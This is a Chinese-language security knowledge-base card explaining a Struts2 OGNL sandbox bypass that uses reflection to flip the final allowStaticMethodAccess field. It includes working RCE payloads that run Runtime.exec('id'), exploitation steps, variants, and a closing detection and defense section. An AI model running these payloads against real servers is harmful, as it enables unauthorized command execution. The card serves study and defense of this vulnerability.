---
id: web-java-framework-struts2-allowstaticmethodaccess-final-reflection-bypass
title: Struts2 2.3.14.2+ OGNL 沙箱绕过：反射 getDeclaredField/setAccessible 改写 final 的 SecurityMemberAccess.allowStaticMethodAccess
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-allowstaticmethodaccess-final-reflection-bypass
tags:
- java
- struts2
- ognl
- sandbox-bypass
- reflection
- memberaccess
- expression-injection
- rce
- defense-bypass
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1300
  verified_at: '2026-12-15T10:51:07+08:00'
  notes: 已对照原文及12张图核对：2.3.14.2 diff 将 allowStaticMethodAccess 改 final 并删 setter、getDeclaredField+setAccessible+Field.set 反射 payload、final 字段改写示例输出 123 均与原文一致；技术卡无 CVE；原文版本区间为演示环境版本且原文声明与漏洞影响范围不对应，已 clear affected_versions；未实机复现。
url: /docs/web/java/framework/struts2/web-java-framework-struts2-allowstaticmethodaccess-final-reflection-bypass/
draft: false
kb_aliases:
- Struts2 allowStaticMethodAccess 反射绕过
- SecurityMemberAccess final 字段绕过
- getDeclaredField allowStaticMethodAccess
- setAccessible 修改 final 字段
- Struts2 2.3.14.2 OGNL 沙箱
- _memberAccess 反射改写
---

## 一句话结论

Struts2 2.3.14.2 把 `SecurityMemberAccess.allowStaticMethodAccess` 改为 `final` 并删除 `setAllowStaticMethodAccess`，使 OGNL 中 `#_memberAccess["allowStaticMethodAccess"]=true` 的直接赋值失效；但 OGNL 表达式可以走 Java 反射：`#f=#_memberAccess.getClass().getDeclaredField('allowStaticMethodAccess'),#f.setAccessible(true),#f.set(#_memberAccess,true)` 改写该 final 实例字段，静态方法调用（`@java.lang.Runtime@getRuntime()` 等）随即恢复，任意 OGNL 注入入口重新变成 RCE。

## 原理

- `#_memberAccess` 指向 OgnlContext 中的 MemberAccess 对象（源码 `private MemberAccess _memberAccess = DEFAULT_MEMBER_ACCESS`），Struts 运行时为 `com.opensymphony.xwork2.ognl.SecurityMemberAccess`（继承 `ognl.DefaultMemberAccess`）。`SecurityMemberAccess` 用 `allowStaticMethodAccess` 控制 OGNL 是否允许 `@类@静态方法` 调用，默认 false。
- 2.3.14.1 之前：该类有 setter `setAllowStaticMethodAccess(boolean)`，OGNL 赋值 `#_memberAccess["allowStaticMethodAccess"]=true` 通过 setter 打开开关（上一代思路见 S2-005/S2-013 用法）。
- 2.3.14.2 的 diff（原文截图）：字段声明变为 `private final boolean allowStaticMethodAccess;`，`setAllowStaticMethodAccess` setter 被删除——走 setter 的路径被堵死，而该版本区间还没有 2.3.20 的 excludedClasses/excludedPackageNamePatterns 黑名单，静态方法访问只靠这个 final 开关限制。
- 绕过：OGNL 可以调用任意 public 方法。`#_memberAccess.getClass()` 拿到 `SecurityMemberAccess` 类，`.getDeclaredField('allowStaticMethodAccess')` 取私有 Field，`setAccessible(true)` 压制访问检查，`#f.set(#_memberAccess, true)` 写入实例字段。Java 反射在 setAccessible(true) 后可以修改 non-static final 实例字段（原文用 `public final char[] value2` 的测试类验证：getDeclaredField → setAccessible(true) → set 成功），final 只是常规路径限制，不是运行时硬约束。
- 开关置 true 后 `@java.lang.Runtime@getRuntime().exec('id')` 等静态调用恢复；回显用 `@org.apache.commons.io.IOUtils@toString(...getInputStream())`。
- 原文实测环境的 `xwork.MethodAccessor.denyMethodExecution` 本身已是 false（调试 context 中键值 "false"），所以 payload 可省去把它置 false 的前缀；若目标该值为 true 仍需先 `#context['xwork.MethodAccessor.denyMethodExecution']=false`。

## 触发条件

- Struts2 处于 2.3.14.2–2.3.20 区间（原文节标题 struts2-2.3.14.1–struts2-2.3.20），存在任意 OGNL 求值入口（S2-013/S2-015/S2-016 等历史注入点或应用自身把用户输入送进 OGNL）；
- 表达式能访问 `#_memberAccess`，且该版本未禁止 `getClass`/`getDeclaredField`/`setAccessible` 反射 API（此区间默认未禁）；
- 运行时 `Field.setAccessible(true)` 可用（非 SecurityManager 拦截），目标字段是 non-static final（可被反射改写）。

## 利用步骤

1. 在 OGNL 注入点表达式中先放反射三连：
   `#f=#_memberAccess.getClass().getDeclaredField('allowStaticMethodAccess'),#f.setAccessible(true),#f.set(#_memberAccess,true)`
2. 若 `xwork.MethodAccessor.denyMethodExecution` 为 true，前置 `#context['xwork.MethodAccessor.denyMethodExecution']=false`。
3. 接 `@java.lang.Runtime@getRuntime().exec('id')`；回显用 `@org.apache.commons.io.IOUtils@toString(...getInputStream())` 或写 response/写文件。
4. 验证：`@java.lang.Runtime@getRuntime()` 不再被拦截即开关生效，响应中出现命令输出。

## PoC

完整形式（含 denyMethodExecution）：

```text
${#context['xwork.MethodAccessor.denyMethodExecution']=false,#f=#_memberAccess.getClass().getDeclaredField('allowStaticMethodAccess'),#f.setAccessible(true),#f.set(#_memberAccess,true),@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec('id').getInputStream())}
```

实测省略版（环境 denyMethodExecution 本来即 false）：

```text
${#f=#_memberAccess.getClass().getDeclaredField('allowStaticMethodAccess'),#f.setAccessible(true),#f.set(#_memberAccess,true),@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec('id').getInputStream())}
```

反射改 final 字段的验证（原文示例）：

```java
public class Test {
    public final char[] value2 = new char[]{'a','b','c','d','e','f'};
    public void testFinal2() throws Exception {
        Field field = Test.class.getDeclaredField("value2");
        field.setAccessible(true);
        field.set(this, new char[]{'1','2','3'});
        System.out.println(this.value2);   // 输出 123
    }
}
```

## 变体与关联

- **前代（直接赋值）**：[[web-java-framework-struts2-s2-005-memberaccess-allowstatic-bypass]]（2.0.0–2.1.8.1，`#_memberAccess.allowStaticMethodAccess=true`）。
- **后继（2.3.20+ blacklist 沙箱）**：[[web-java-framework-struts2-ognl-sandbox-excluded-classes-bypass]]（2.3.20–2.3.29 覆写 `#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS`；2.3.30+/2.5.2+ 用 OgnlUtil 单例 clear 黑名单）。2.3.20 起 excludedClasses 把 java.lang.Object/Runtime/Class 等排除，本卡的反射思路受其约束，需换用关联卡思路。
- **同文入口**：[[web-java-framework-struts2-s2-013-includeparams-ognl-rce]]、[[web-java-framework-struts2-s2-015-wildcard-result-ognl-rce]]；旧版版本匹配卡 [[web-java-framework-struts2-s2-016-legacy-version-ognl-rce]]。
- 变体：`getClass().getDeclaredField(...)` 可换 `getSuperclass()` 或直接对 `SecurityMemberAccess` 类反射；字段也可改为清空 `excludedClasses`（更高版本）；回显可换 `ProcessBuilder` + `IOUtils.copy`。
- 边界：OGNL 层面若另行禁用了反射 API 或 JDK 限制 `setAccessible`（SecurityManager/模块封装），本链被截断。

## 检测与防御

- 根因仍是 OGNL 注入入口：修复各 S2 注入点并升级到 2.3.20+（引入 excludedClasses 沙箱），更高版本继续加固。
- 检测：OGNL 载荷中出现 `_memberAccess`、`getDeclaredField`、`setAccessible`、`allowStaticMethodAccess`、`Field.set`、`@java.lang.Runtime@` 等关键字组合；WAF/日志告警；RASP 监控 OGNL 求值调用栈里的反射调用。
- 运行层：最小权限运行、禁用子进程派生、启用 JEP 290/安全管理器类限制（新 JDK 默认禁止对非静态 final 之外的敏感反射）。
- 审计：自研或旧系统的 OGNL 求值入口（标签属性、参数名、result location 等）统一做白名单，不把用户输入送入表达式引擎。
